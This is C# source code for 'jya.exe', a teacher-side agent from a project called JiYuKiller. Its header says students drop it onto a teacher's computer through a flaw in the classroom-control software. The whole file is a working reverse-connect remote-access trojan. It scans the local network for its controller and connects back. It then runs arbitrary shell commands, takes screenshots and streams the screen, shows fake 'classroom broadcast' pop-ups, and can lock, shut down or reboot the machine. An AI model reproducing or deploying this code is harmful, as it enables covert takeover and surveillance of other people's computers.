// JiYuKiller 教师端精简代理（载荷名 jya.exe，.NET Framework 4.x / C#5，WinExe 无控制台）
// 由学生端通过教师端漏洞投放后，经 UDP 9452 发现学生端控制面（或回连上次地址/同网段扫描），
// 反向连接 TCP 9451，复用 JiYuKiller.Core.Agent 的 JSON 帧协议：hello / cmd / reply / stream。
// 支持：exec、msg（TopMost 广播弹窗）、msgclose、screenshot、screenstart/screenstop、lock、shutdown、reboot、info。
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Windows.Forms;

static class Agent
{
    [DllImport("user32.dll")]
    static extern bool SetProcessDPIAware();
    [DllImport("user32.dll")]
    static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
    [DllImport("user32.dll")]
    static extern bool IsWindowVisible(IntPtr hWnd);
    [DllImport("user32.dll", SetLastError = true)]
    static extern bool SetWindowPos(IntPtr hWnd, IntPtr hWndInsertAfter, int X, int Y, int cx, int cy, uint uFlags);

    static readonly object SendLock = new object();
    static readonly object MsgLock = new object();
    static readonly List<Form> Popups = new List<Form>();
    static volatile NetworkStream _stream;
    static TcpClient _client;
    static string _lastController = "";
    static int _lastPort = 9451;
    static volatile bool _streaming;
    static int _streamGen;
    static long _streamId;
    static int _streamFps = 4;
    static long _seq;

    [STAThread]
    static void Main()
    {
        bool created;
        using (Mutex only = new Mutex(true, "Local\\JYK.TeacherAgent.v1", out created))
        {
            if (!created) return; // 多次 WinExec 命中时只保留一个常驻实例
            try { SetProcessDPIAware(); } catch { }
            Thread t = new Thread(RunForever);
            t.IsBackground = true;
            t.Name = "jyk-teacher-agent";
            t.Start();
            Thread.Sleep(Timeout.Infinite);
        }
    }

    static void RunForever()
    {
        while (true)
        {
            TcpClient c = null;
            try
            {
                c = ConnectController();
                if (c == null) { Thread.Sleep(1500); continue; }
                _client = c;
                c.NoDelay = true;
                _stream = c.GetStream();
                SendJson(Hello());
                NetworkStream ns = c.GetStream();
                while (true)
                {
                    string line = ReadFrame(ns);
                    if (line == null) break;
                    Handle(line);
                }
            }
            catch { }
            finally
            {
                _streaming = false;
                _streamGen++;
                _stream = null;
                try { if (c != null) c.Close(); } catch { }
                _client = null;
            }
            Thread.Sleep(1200);
        }
    }

    // ================= 发现学生端控制面（只从被控端发起出站连接） =================
    static TcpClient ConnectController()
    {
        if (_lastController.Length > 0)
        {
            TcpClient again = TryConnect(_lastController, _lastPort, 800);
            if (again != null) return again;
        }
        TcpClient c = DiscoverByBroadcast();
        if (c != null) return c;
        foreach (string ip in CandidateIps())
        {
            c = TryConnect(ip, 9451, 90);
            if (c != null) { _lastController = ip; _lastPort = 9451; return c; }
        }
        return null;
    }

    static TcpClient DiscoverByBroadcast()
    {
        string ackIp = null; int ackPort = 9451;
        UdpClient udp = null;
        try
        {
            udp = new UdpClient(new IPEndPoint(IPAddress.Any, 0));
            udp.EnableBroadcast = true;
            byte[] beacon = Encoding.ASCII.GetBytes("JYKDISC1 " + Environment.MachineName);
            List<IPAddress> targets = BroadcastTargets();
            for (int round = 0; round < 3; round++)
            {
                foreach (IPAddress t in targets)
                {
                    try { udp.Send(beacon, beacon.Length, new IPEndPoint(t, 9452)); } catch { }
                }
                Thread.Sleep(60);
            }
            udp.Client.ReceiveTimeout = 250;
            DateTime deadline = DateTime.UtcNow.AddMilliseconds(1600);
            while (DateTime.UtcNow < deadline)
            {
                try
                {
                    IPEndPoint ep = new IPEndPoint(IPAddress.Any, 0);
                    byte[] data = udp.Receive(ref ep);
                    string s = Encoding.ASCII.GetString(data);
                    if (s.StartsWith("JYKACK1", StringComparison.Ordinal))
                    {
                        string[] parts = s.Split(' ');
                        int port;
                        if (parts.Length > 1 && int.TryParse(parts[1], out port) && port > 0 && port < 65536) ackPort = port;
                        ackIp = ep.Address.ToString();
                        break;
                    }
                }
                catch (SocketException se)
                {
                    if (se.SocketErrorCode != SocketError.TimedOut && se.SocketErrorCode != SocketError.WouldBlock) break;
                }
            }
        }
        catch { }
        finally { try { if (udp != null) udp.Close(); } catch { } }
        if (ackIp == null) return null;
        TcpClient c = TryConnect(ackIp, ackPort, 1500);
        if (c != null) { _lastController = ackIp; _lastPort = ackPort; }
        return c;
    }

    static List<IPAddress> BroadcastTargets()
    {
        var list = new List<IPAddress>();
        try
        {
            foreach (NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (ni.OperationalStatus != OperationalStatus.Up) continue;
                if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                foreach (UnicastIPAddressInformation ua in ni.GetIPProperties().UnicastAddresses)
                {
                    if (ua.Address.AddressFamily != AddressFamily.InterNetwork || ua.IPv4Mask == null) continue;
                    byte[] ip = ua.Address.GetAddressBytes();
                    byte[] mask = ua.IPv4Mask.GetAddressBytes();
                    byte[] bc = new byte[4];
                    for (int i = 0; i < 4; i++) bc[i] = (byte)(ip[i] | (byte)~mask[i]);
                    var b = new IPAddress(bc);
                    if (!list.Contains(b)) list.Add(b);
                }
            }
        }
        catch { }
        var all = IPAddress.Broadcast;
        if (!list.Contains(all)) list.Add(all);
        return list;
    }

    static IEnumerable<string> CandidateIps()
    {
        var result = new List<string>();
        try
        {
            foreach (NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (ni.OperationalStatus != OperationalStatus.Up) continue;
                if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                foreach (UnicastIPAddressInformation ua in ni.GetIPProperties().UnicastAddresses)
                {
                    if (ua.Address.AddressFamily != AddressFamily.InterNetwork) continue;
                    byte[] b = ua.Address.GetAddressBytes();
                    string me = ua.Address.ToString();
                    // 校园网常见 /24 或更小；若掩码大于 /24（例如 /16）也只扫本机所在 /24，避免 6 万地址扫描
                    for (int host = 1; host <= 254; host++)
                    {
                        string ip = b[0] + "." + b[1] + "." + b[2] + "." + host;
                        if (ip != me && !result.Contains(ip)) result.Add(ip);
                    }
                }
            }
        }
        catch { }
        return result;
    }

    static TcpClient TryConnect(string ip, int port, int timeoutMs)
    {
        TcpClient c = null;
        try
        {
            c = new TcpClient();
            IAsyncResult ar = c.BeginConnect(ip, port, null, null);
            if (!ar.AsyncWaitHandle.WaitOne(timeoutMs, false)) { try { c.Close(); } catch { } return null; }
            c.EndConnect(ar);
            return c;
        }
        catch { try { if (c != null) c.Close(); } catch { } return null; }
    }

    // ================= 帧收发 =================
    static NetworkStream StreamOrNull() { return _stream; }

    static string ReadFrame(NetworkStream s)
    {
        byte[] h = new byte[4]; int got = 0;
        while (got < 4)
        {
            int n;
            try { n = s.Read(h, got, 4 - got); } catch { return null; }
            if (n <= 0) return null;
            got += n;
        }
        int len = BitConverter.ToInt32(h, 0);
        if (len <= 0 || len > 32 * 1024 * 1024) return null;
        byte[] buf = new byte[len]; got = 0;
        while (got < len)
        {
            int n;
            try { n = s.Read(buf, got, len - got); } catch { return null; }
            if (n <= 0) return null;
            got += n;
        }
        return Encoding.UTF8.GetString(buf);
    }

    static void SendJson(string json)
    {
        byte[] body = Encoding.UTF8.GetBytes(json);
        lock (SendLock)
        {
            NetworkStream s = _stream;
            if (s == null) throw new IOException("control channel offline");
            byte[] h = BitConverter.GetBytes(body.Length);
            s.Write(h, 0, 4);
            s.Write(body, 0, body.Length);
            s.Flush();
        }
    }

    static string Hello()
    {
        long started = (long)(DateTime.UtcNow - new DateTime(1970, 1, 1, 0, 0, 0, DateTimeKind.Utc)).TotalSeconds;
        string os = Environment.OSVersion.VersionString.Replace("Microsoft Windows NT ", "Windows ").Replace("Microsoft Windows ", "Windows ");
        return "{\"type\":\"hello\",\"name\":\"" + Esc(Environment.MachineName) + "\",\"ip\":\"" + Esc(GetLocalIPv4()) + "\",\"mac\":\"" + Esc(GetMac()) +
               "\",\"user\":\"" + Esc(Environment.UserName) + "\",\"os\":\"" + Esc(os) + "\",\"ver\":\"teacher-agent 1.0\",\"startedAt\":" + started + "}";
    }

    static string GetLocalIPv4()
    {
        try
        {
            foreach (NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (ni.OperationalStatus != OperationalStatus.Up) continue;
                if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                foreach (UnicastIPAddressInformation ua in ni.GetIPProperties().UnicastAddresses)
                {
                    if (ua.Address.AddressFamily != AddressFamily.InterNetwork) continue;
                    string s = ua.Address.ToString();
                    if (s.StartsWith("127.") || s.StartsWith("169.254.")) continue;
                    return s;
                }
            }
        }
        catch { }
        return "";
    }

    static string GetMac()
    {
        try
        {
            foreach (NetworkInterface ni in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (ni.OperationalStatus != OperationalStatus.Up) continue;
                if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                byte[] a = ni.GetPhysicalAddress().GetAddressBytes();
                if (a != null && a.Length == 6)
                {
                    var sb = new StringBuilder();
                    for (int i = 0; i < a.Length; i++) { if (i > 0) sb.Append(':'); sb.Append(a[i].ToString("X2")); }
                    return sb.ToString();
                }
            }
        }
        catch { }
        return "";
    }

    // ================= 指令分发 =================
    static void Handle(string json)
    {
        string type = JsonString(json, "type");
        if (type == "ping") { try { SendJson("{\"type\":\"pong\"}"); } catch { } return; }
        if (type != "cmd") return;
        long id = JsonLong(json, "id");
        string kind = JsonString(json, "kind");
        string payload = json;
        Thread t = new Thread(delegate () { Execute(id, kind, payload); });
        t.IsBackground = true;
        t.Start();
    }

    static void Execute(long id, string kind, string json)
    {
        bool ok = true; string data = ""; string error = "";
        try
        {
            switch (kind)
            {
                case "exec":
                    {
                        string cmd = (JsonString(json, "cmd") + " " + JsonString(json, "args")).Trim();
                        string outp, errp; bool finished = Exec(cmd, out outp, out errp);
                        data = (outp.Length > 0 && errp.Length > 0) ? outp + "\r\n" + errp : outp + errp;
                        if (!finished) data += (data.Length > 0 ? "\r\n" : "") + "[执行超过 20 秒，已终止]";
                        break;
                    }
                case "msg":
                    {
                        string text = JsonString(json, "text");
                        string title = JsonString(json, "title");
                        if (title.Length == 0) title = "教务广播";
                        data = StartPopup(title, text);
                        if (data.StartsWith("广播窗创建失败", StringComparison.Ordinal)) { ok = false; error = data; data = ""; }
                        break;
                    }
                case "msgclose":
                    {
                        int n = ClosePopups();
                        data = "已关闭 " + n + " 个消息窗口";
                        break;
                    }
                case "screenshot":
                    {
                        using (Bitmap bmp = CaptureScreen()) { data = Convert.ToBase64String(ToJpeg(bmp, 60)); }
                        break;
                    }
                case "screenstart":
                    {
                        int fps = (int)JsonLong(json, "fps");
                        if (fps <= 0) fps = 4; if (fps > 12) fps = 12;
                        Interlocked.Exchange(ref _streamId, id);
                        _streamFps = fps;
                        lock (MsgLock)
                        {
                            _streamGen++;
                            int gen = _streamGen;
                            _streaming = true;
                            Thread st = new Thread(delegate () { ScreenLoop(gen); });
                            st.IsBackground = true; st.Name = "jyk-screen"; st.Start();
                        }
                        data = "screen stream fps=" + fps;
                        break;
                    }
                case "screenstop":
                    { _streaming = false; lock (MsgLock) { _streamGen++; } data = "screen stopped"; break; }
                case "lock":
                    {
                        Process.Start(new ProcessStartInfo("rundll32.exe", "user32.dll,LockWorkStation") { UseShellExecute = false, CreateNoWindow = true });
                        data = "workstation locked";
                        break;
                    }
                case "shutdown":
                    {
                        Process.Start(new ProcessStartInfo("shutdown.exe", "/s /t 0 /f") { UseShellExecute = false, CreateNoWindow = true });
                        data = "shutdown scheduled";
                        break;
                    }
                case "reboot":
                    {
                        Process.Start(new ProcessStartInfo("shutdown.exe", "/r /t 0 /f") { UseShellExecute = false, CreateNoWindow = true });
                        data = "reboot scheduled";
                        break;
                    }
                case "info":
                    {
                        data = "{\\\"machine\\\":\\\"" + Esc(Environment.MachineName) + "\\\",\\\"user\\\":\\\"" + Esc(Environment.UserName) + "\\\",\\\"ver\\\":\\\"teacher-agent 1.0\\\"}";
                        break;
                    }
                default:
                    { ok = false; error = "teacher-agent 不支持命令 " + kind; break; }
            }
        }
        catch (Exception ex) { ok = false; error = ex.Message; }
        try { SendJson("{\"type\":\"reply\",\"id\":" + id + ",\"ok\":" + (ok ? "true" : "false") + ",\"data\":\"" + Esc(data ?? "") + "\",\"error\":\"" + Esc(error ?? "") + "\"}"); }
        catch { }
    }

    // ================= 远程命令 =================
    static bool Exec(string command, out string stdout, out string stderr)
    {
        stdout = ""; stderr = "";
        if (command.Length == 0) return true;
        ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/d /s /c \"" + command + "\"");
        psi.UseShellExecute = false;
        psi.CreateNoWindow = true;
        psi.RedirectStandardOutput = true;
        psi.RedirectStandardError = true;
        try { psi.StandardOutputEncoding = Encoding.Default; psi.StandardErrorEncoding = Encoding.Default; } catch { }
        var box = new ExecBox();
        using (Process p = Process.Start(psi))
        {
            Thread t1 = new Thread(delegate () { try { box.Out = p.StandardOutput.ReadToEnd(); } catch { } });
            Thread t2 = new Thread(delegate () { try { box.Err = p.StandardError.ReadToEnd(); } catch { } });
            t1.IsBackground = true; t2.IsBackground = true; t1.Start(); t2.Start();
            bool exited = p.WaitForExit(20000);
            if (!exited) { try { p.Kill(); } catch { } try { p.WaitForExit(1500); } catch { } }
            t1.Join(2500); t2.Join(2500);
            stdout = (box.Out ?? "").Trim();
            stderr = (box.Err ?? "").Trim();
            return exited;
        }
    }

    class ExecBox { public string Out = ""; public string Err = ""; }

    // ================= 广播消息弹窗（TopMost，独立 STA 线程） =================
    static void PopupLog(string msg)
    {
        try
        {
            string path = Path.Combine(Path.GetTempPath(), "jyk_agent_popup.log");
            File.AppendAllText(path, DateTime.Now.ToString("yyyy-MM-dd HH:mm:ss.fff") + " " + msg + "\r\n", Encoding.UTF8);
        }
        catch { }
    }

    // v1.1：不使用 Application.Run(Form)（在后台 STA 线程上实测偶发只建句柄不显示），
    // 改为显式 Show + DoEvents 自泵消息；并把真实结果同步回给控制端，失败时带异常文本。
    static string StartPopup(string title, string text)
    {
        string error = "";
        ManualResetEvent ready = new ManualResetEvent(false);
        Thread t = new Thread(delegate ()
        {
            MsgForm f = null;
            try
            {
                PopupLog("thread begin, title=" + title + ", textLen=" + text.Length);
                f = new MsgForm(title, text);
                lock (MsgLock) { Popups.Add(f); }
                f.FormClosed += delegate (object s, FormClosedEventArgs e) { lock (MsgLock) { Popups.Remove(f); } };
                PopupLog("constructed hwnd=" + f.Handle + " visible=" + f.Visible + " bounds=" + f.Bounds);
                f.Show();
                // v1.1：真机实测后台 STA 线程上 WinForms 的 Visible 属性为 true，但 IsWindowVisible 仍为 0；
                // 用原生 ShowWindow + SetWindowPos(HWND_TOPMOST) 强制把窗真正显示到教师桌面。
                ShowWindow(f.Handle, 5);
                SetWindowPos(f.Handle, new IntPtr(-1), 0, 0, 0, 0, 0x0001 | 0x0002 | 0x0040);
                f.Activate();
                f.BringToFront();
                PopupLog("shown visible=" + f.Visible + " osVisible=" + IsWindowVisible(f.Handle) + " hwnd=" + f.Handle + " bounds=" + f.Bounds);
                ready.Set();
                while (!f.IsDisposed && !f.Disposing)
                {
                    Application.DoEvents();
                    Thread.Sleep(15);
                }
                PopupLog("thread end (closed)");
            }
            catch (Exception ex)
            {
                error = ex.GetType().Name + ": " + ex.Message;
                PopupLog("ERROR " + ex);
                try { ready.Set(); } catch { }
                try { if (f != null && !f.IsDisposed) { lock (MsgLock) { Popups.Remove(f); } f.Dispose(); } } catch { }
            }
        });
        t.SetApartmentState(ApartmentState.STA);
        t.IsBackground = true;
        t.Name = "jyk-popup";
        t.Start();
        if (!ready.WaitOne(2500))
        {
            PopupLog("timeout waiting popup thread");
            return "广播窗创建失败：等待窗口线程超时";
        }
        Thread.Sleep(60);
        if (error.Length > 0) return "广播窗创建失败：" + error;
        return "已弹出广播消息（" + text.Length + " 字）";
    }

    static int ClosePopups()
    {
        List<Form> copy;
        lock (MsgLock) { copy = new List<Form>(Popups); Popups.Clear(); }
        int n = 0;
        foreach (Form f in copy)
        {
            try
            {
                if (!f.IsDisposed)
                {
                    Form cap = f; n++;
                    try { cap.BeginInvoke((MethodInvoker)delegate () { cap.Close(); }); }
                    catch { try { cap.Close(); } catch { } }
                }
            }
            catch { }
        }
        return n;
    }

    class MsgForm : Form
    {
        public MsgForm(string title, string text)
        {
            Text = "JiYuKiller 广播消息 - " + title;
            FormBorderStyle = FormBorderStyle.FixedDialog;
            MaximizeBox = false; MinimizeBox = false;
            StartPosition = FormStartPosition.Manual;
            TopMost = true;
            ShowInTaskbar = true;
            BackColor = Color.FromArgb(20, 36, 58);
            Rectangle wa = Screen.PrimaryScreen.WorkingArea;
            Width = Math.Min(860, Math.Max(520, wa.Width - 160));
            Height = Math.Min(430, Math.Max(300, wa.Height - 160));
            Left = wa.Left + (wa.Width - Width) / 2;
            Top = wa.Top + (wa.Height - Height) / 2;

            Label head = new Label();
            head.Text = "【课堂广播】" + title;
            head.Left = 32; head.Top = 22; head.Width = Width - 64; head.Height = 46;
            head.Font = new Font("Microsoft YaHei UI", 19F, FontStyle.Bold);
            head.ForeColor = Color.FromArgb(120, 210, 255);
            head.BackColor = BackColor;

            Label body = new Label();
            body.Text = text;
            body.Left = 32; body.Top = 82; body.Width = Width - 64; body.Height = Height - 186;
            body.Font = new Font("Microsoft YaHei UI", 16F, FontStyle.Bold);
            body.ForeColor = Color.White;
            body.BackColor = BackColor;
            body.TextAlign = ContentAlignment.MiddleLeft;
            body.AutoEllipsis = true;

            Button ok = new Button();
            ok.Text = "我知道了";
            ok.Width = 190; ok.Height = 50;
            ok.Left = Width - 190 - 46; ok.Top = Height - 92;
            ok.Font = new Font("Microsoft YaHei UI", 12F, FontStyle.Bold);
            ok.BackColor = Color.FromArgb(0, 120, 212);
            ok.ForeColor = Color.White;
            ok.FlatStyle = FlatStyle.Flat;
            ok.FlatAppearance.BorderSize = 0;
            ok.Cursor = Cursors.Hand;
            ok.Click += delegate (object s, EventArgs e) { Close(); };
            AcceptButton = ok;

            Controls.Add(head); Controls.Add(body); Controls.Add(ok);
            Shown += delegate (object s, EventArgs e) { try { Activate(); BringToFront(); } catch { } };
        }
    }

    // ================= 屏幕采集 / JPEG / 流 =================
    static Bitmap CaptureScreen()
    {
        Rectangle vs = SystemInformation.VirtualScreen;
        if (vs.Width <= 0 || vs.Height <= 0) vs = Screen.PrimaryScreen.Bounds;
        Bitmap bmp = new Bitmap(vs.Width, vs.Height, PixelFormat.Format24bppRgb);
        using (Graphics g = Graphics.FromImage(bmp))
        {
            g.CopyFromScreen(vs.Left, vs.Top, 0, 0, vs.Size, CopyPixelOperation.SourceCopy);
        }
        return bmp;
    }

    static byte[] ToJpeg(Bitmap bmp, long quality)
    {
        ImageCodecInfo codec = null;
        foreach (ImageCodecInfo c in ImageCodecInfo.GetImageEncoders())
            if (c.FormatID == ImageFormat.Jpeg.Guid) { codec = c; break; }
        using (MemoryStream ms = new MemoryStream())
        {
            if (codec != null)
            {
                using (EncoderParameters ep = new EncoderParameters(1))
                {
                    ep.Param[0] = new EncoderParameter(System.Drawing.Imaging.Encoder.Quality, quality);
                    bmp.Save(ms, codec, ep);
                }
            }
            else bmp.Save(ms, ImageFormat.Jpeg);
            return ms.ToArray();
        }
    }

    static void ScreenLoop(int gen)
    {
        long seq = 0;
        while (_streaming && gen == _streamGen)
        {
            DateTime t0 = DateTime.UtcNow;
            try
            {
                byte[] jpg;
                using (Bitmap bmp = CaptureScreen()) { jpg = ToJpeg(bmp, 55); }
                string b64 = Convert.ToBase64String(jpg);
                long sid = Interlocked.Read(ref _streamId);
                seq++;
                SendJson("{\"type\":\"stream\",\"id\":" + sid + ",\"kind\":\"jpeg\",\"frame\":\"" + b64 + "\",\"seq\":" + seq + "}");
            }
            catch { }
            int interval = 1000 / Math.Max(1, _streamFps);
            int spent = (int)(DateTime.UtcNow - t0).TotalMilliseconds;
            if (spent < interval) Thread.Sleep(interval - spent);
        }
    }

    // ================= 极简 JSON（只解析控制面发送的扁平 cmd 对象） =================
    static string Esc(string s)
    {
        if (s == null) return "";
        var sb = new StringBuilder(s.Length + 16);
        foreach (char c in s)
        {
            switch (c)
            {
                case '"': sb.Append("\\\""); break;
                case '\\': sb.Append("\\\\"); break;
                case '\b': sb.Append("\\b"); break;
                case '\f': sb.Append("\\f"); break;
                case '\n': sb.Append("\\n"); break;
                case '\r': sb.Append("\\r"); break;
                case '\t': sb.Append("\\t"); break;
                default:
                    if (c < 0x20) sb.Append("\\u" + ((int)c).ToString("x4"));
                    else sb.Append(c);
                    break;
            }
        }
        return sb.ToString();
    }

    /// <summary>返回顶层对象中 key 对应值起始下标（跳过字符串字面量与嵌套对象）。</summary>
    static int FindValue(string s, string key)
    {
        int depth = 0;
        for (int i = 0; i < s.Length; i++)
        {
            char c = s[i];
            if (c == '{') { depth++; continue; }
            if (c == '}') { depth--; continue; }
            if (c == '"' && depth == 1)
            {
                int j = i + 1;
                var sb = new StringBuilder();
                while (j < s.Length)
                {
                    char d = s[j];
                    if (d == '\\') { if (j + 1 < s.Length) sb.Append(s[j + 1]); j += 2; continue; }
                    if (d == '"') break;
                    sb.Append(d); j++;
                }
                string token = sb.ToString();
                if (token == key)
                {
                    int k = j + 1;
                    while (k < s.Length && char.IsWhiteSpace(s[k])) k++;
                    if (k < s.Length && s[k] == ':') return k + 1;
                }
                i = j;
            }
        }
        return -1;
    }

    static string JsonString(string s, string key)
    {
        int pos = FindValue(s, key);
        if (pos < 0) return "";
        while (pos < s.Length && char.IsWhiteSpace(s[pos])) pos++;
        if (pos >= s.Length || s[pos] != '"') return "";
        pos++;
        var sb = new StringBuilder();
        while (pos < s.Length)
        {
            char c = s[pos++];
            if (c == '"') break;
            if (c != '\\') { sb.Append(c); continue; }
            if (pos >= s.Length) break;
            char e = s[pos++];
            switch (e)
            {
                case 'n': sb.Append('\n'); break;
                case 'r': sb.Append('\r'); break;
                case 't': sb.Append('\t'); break;
                case 'b': sb.Append('\b'); break;
                case 'f': sb.Append('\f'); break;
                case 'u':
                    {
                        if (pos + 4 <= s.Length)
                        {
                            int code;
                            if (int.TryParse(s.Substring(pos, 4), System.Globalization.NumberStyles.HexNumber, System.Globalization.CultureInfo.InvariantCulture, out code))
                            { sb.Append((char)code); pos += 4; }
                        }
                        break;
                    }
                default: sb.Append(e); break;
            }
        }
        return sb.ToString();
    }

    static long JsonLong(string s, string key)
    {
        int pos = FindValue(s, key);
        if (pos < 0) return 0;
        while (pos < s.Length && char.IsWhiteSpace(s[pos])) pos++;
        int start = pos;
        if (pos < s.Length && s[pos] == '-') pos++;
        while (pos < s.Length && s[pos] >= '0' && s[pos] <= '9') pos++;
        long v;
        long.TryParse(s.Substring(start, pos - start), out v);
        return v;
    }
}
